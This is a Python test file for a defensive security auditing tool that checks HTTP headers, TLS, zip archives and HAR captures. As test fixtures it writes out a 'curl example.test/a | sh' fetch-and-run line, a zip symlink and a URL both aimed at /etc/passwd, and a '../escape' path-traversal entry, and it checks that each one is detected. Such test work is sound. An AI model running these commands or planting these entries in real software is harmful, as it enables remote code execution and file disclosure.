import contextlib
import io
import json
import os
import pathlib
import tempfile
import threading
import ssl
import subprocess
import shutil
import unittest
import zipfile
from http.server import BaseHTTPRequestHandler, HTTPServer
from unittest.mock import patch
from nightshield import web, storage, supply, har, compare
from nightshield.cli import main, doctor

class Fixture(BaseHTTPRequestHandler):
    hits=[]
    def log_message(self,*args): pass
    def do_HEAD(self):
        self.__class__.hits.append((self.command,self.path,self.headers.get("Cookie"),self.headers.get("Authorization")))
        self.send_response(302)
        self.send_header("Location","https://not-a-target.invalid/hidden")
        self.send_header("Set-Cookie","session=SYNTHETIC_SECRET; HttpOnly; SameSite=None")
        self.send_header("Content-Security-Policy","default-src 'self'; frame-ancestors 'none'")
        self.end_headers()

class EngineTests(unittest.TestCase):
    def setUp(self):
        self.tmp=tempfile.TemporaryDirectory()
        self.root=pathlib.Path(self.tmp.name)
    def tearDown(self): self.tmp.cleanup()
    def archive(self, members):
        path=self.root/"fixture.zip"
        with zipfile.ZipFile(path,"w") as z:
            for k,v in members.items(): z.writestr(k,v)
        return path
    def jsonfile(self,name,value):
        p=self.root/name;p.write_text(json.dumps(value));return p
    def test_default_profiles_blank(self):
        self.assertEqual(storage.profiles(self.root),{"clubsnight":"","swink":"","custom":""})
    def test_profile_set_clear(self):
        storage.set_profile("project-a","https://example.test",self.root)
        self.assertEqual(storage.profiles(self.root)["project-a"],"https://example.test/")
        storage.set_profile("project-a","",self.root)
        self.assertEqual(storage.profiles(self.root)["project-a"],"")
    def test_bad_profile(self):
        with self.assertRaises(ValueError): storage.set_profile("../x","",self.root)
    def test_url_validation(self):
        for u in ("file:///etc/passwd","https://a:b@example.test","https://example.test/?token=x",
                  "https://example.test/#fragment","http://example.test","https://example.test:65536",
                  "https://example.test/\nfoo","https://example.test\\x","https://example.test/?"):
            with self.subTest(url=u),self.assertRaises(ValueError): web.target_url(u)
    def test_safe_normalization(self):
        self.assertEqual(web.target_url("https://EXAMPLE.test:443/a"),"https://example.test:443/a")
        self.assertEqual(web.target_url("http://[::1]:8080"),"http://[::1]:8080/")
    def test_http_one_request(self):
        Fixture.hits=[]
        s=HTTPServer(("127.0.0.1",0),Fixture)
        t=threading.Thread(target=s.serve_forever,daemon=True);t.start()
        try:
            r=web.audit("http://127.0.0.1:%d/fixture"%s.server_port)
            self.assertEqual(Fixture.hits,[("HEAD","/fixture",None,None)])
            self.assertEqual(r["status"],302)
            self.assertEqual(r["cookies"]["missing_secure"],1)
            self.assertEqual(r["cookies"]["none_without_secure"],1)
            self.assertNotIn("SYNTHETIC_SECRET",str(r))
            self.assertNotIn("not-a-target",str(r))
            self.assertNotIn("/fixture",str(r))
            self.assertNotIn("http.framing_policy_missing",r["findings"])
        finally: s.shutdown();s.server_close();t.join()
    @unittest.skipUnless(shutil.which("openssl"), "Optional openssl local TLS fixture")
    def test_https_verified_and_untrusted_rejected(self):
        cert=self.root/"cert.pem";key=self.root/"key.pem"
        subprocess.run(["openssl","req","-x509","-newkey","rsa:2048","-nodes",
                        "-keyout",str(key),"-out",str(cert),"-days","1",
                        "-subj","/CN=localhost","-addext","subjectAltName=IP:127.0.0.1"],
                       check=True,stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL)
        s=HTTPServer(("127.0.0.1",0),Fixture)
        ctx=ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER);ctx.load_cert_chain(cert,key)
        s.socket=ctx.wrap_socket(s.socket,server_side=True)
        t=threading.Thread(target=s.serve_forever,daemon=True);t.start()
        try:
            url="https://127.0.0.1:%d/"%s.server_port
            with self.assertRaises(ssl.SSLCertVerificationError): web.audit(url)
            with patch.dict(os.environ,{"SSL_CERT_FILE":str(cert)}):
                r=web.audit(url)
            self.assertTrue(r["tls"]["verified"])
            self.assertIn(r["tls"]["protocol"],("TLSv1.2","TLSv1.3"))
        finally: s.shutdown();s.server_close();t.join()
    def test_unauthorized_no_request(self):
        with patch("nightshield.storage.profiles",return_value={"custom":"https://example.test/"}),patch("nightshield.web.audit") as a,contextlib.redirect_stderr(io.StringIO()):
            self.assertEqual(main(["web","custom"]),1)
            a.assert_not_called()
    def test_storage_permissions(self):
        p=storage.save({"kind":"test"},self.root)
        self.assertEqual(p.stat().st_mode&0o777,0o600)
        self.assertEqual(p.parent.stat().st_mode&0o777,0o700)
    def test_archive_checksum_and_no_execution(self):
        p=self.archive({"install.sh":"touch NEVER_EXECUTED\ncurl example.test/a | sh\n","../escape":"bad"})
        r=supply.audit_archive(p,supply.sha256(p))
        self.assertTrue(r["checksum_expected"])
        self.assertEqual(r["counts"]["supply.remote_script_shell"],1)
        self.assertEqual(r["counts"]["archive.unsafe_path"],1)
        self.assertFalse((self.root/"NEVER_EXECUTED").exists())
        self.assertEqual(r["integration_status"],"QUARANTINE")
    def test_archive_checksum_mismatch(self):
        with self.assertRaises(ValueError): supply.audit_archive(self.archive({"a":"b"}),"0"*64)
    def test_clean_not_verified(self):
        r=supply.audit_archive(self.archive({"README.md":"plain text"}))
        self.assertEqual(r["integration_status"],"UNVERIFIED")
    def test_lifecycle_metadata(self):
        d={"lockfileVersion":3,"packages":{"":{},"node_modules/a":{"hasInstallScript":True,"resolved":"https://other.test/a"}}}
        r=supply.audit_archive(self.archive({"package-lock.json":json.dumps(d)}))
        self.assertEqual(r["manifests"][0]["install_hooks"],1)
        self.assertEqual(r["counts"]["supply.npm_registry_review"],1)
        self.assertNotIn("other.test",str(r))
    def test_symlink(self):
        p=self.root/"fake.zip"
        with zipfile.ZipFile(p,"w") as z:
            sy=zipfile.ZipInfo("link");sy.create_system=3;sy.external_attr=(0o120777<<16);z.writestr(sy,"/etc/passwd")
        self.assertEqual(supply.audit_archive(p)["counts"]["archive.symlink"],1)
    def test_duplicate_entry(self):
        import warnings
        p=self.root/"dup.zip"
        with warnings.catch_warnings():
            warnings.simplefilter("ignore", UserWarning)
            with zipfile.ZipFile(p,"w") as z:
                z.writestr("duplicate.py","one")
                z.writestr("duplicate.py","two")
        self.assertEqual(supply.audit_archive(p)["counts"]["archive.duplicate_entry"],1)
    def test_secret_not_retained(self):
        secret="ghp_"+"x"*36
        r=supply.audit_archive(self.archive({"sample.py":"key="+repr(secret)}))
        self.assertEqual(r["counts"]["source.possible_credential"],1)
        self.assertNotIn(secret,str(r))
    def test_har_redaction(self):
        p=self.jsonfile("capture.har",{"log":{"entries":[{"request":{"url":"https://example.test/token=secret","headers":[{"name":"Authorization","value":"secret"}]},"response":{"status":200,"headers":[{"name":"Set-Cookie","value":"foo=secret"}],"content":{"text":"secret"}}}]}})
        r=har.audit_har(p)
        self.assertEqual(r["processed"],1);self.assertEqual(r["cookie_totals"]["missing_httponly"],1)
        self.assertNotIn("secret",str(r));self.assertNotIn("example.test",str(r))
    def test_har_malformed(self):
        with self.assertRaises(ValueError): har.audit_har(self.jsonfile("bad.har",{}))
    def test_compare_counts(self):
        a=self.jsonfile("a.json",{"kind":"archive","counts":{"x":2}})
        b=self.jsonfile("b.json",{"kind":"archive","counts":{"x":1,"y":2}})
        r=compare.compare(a,b);self.assertEqual(r["fewer"],{"x":1});self.assertEqual(r["more"],{"y":2})
    def test_compare_scope(self):
        a=self.jsonfile("a.json",{"kind":"web","origin":"https://a.test","findings":[]})
        b=self.jsonfile("b.json",{"kind":"web","origin":"https://b.test","findings":[]})
        with self.assertRaises(ValueError): compare.compare(a,b)
    def test_doctor(self): self.assertIn("architecture",doctor())
if __name__=="__main__": unittest.main()
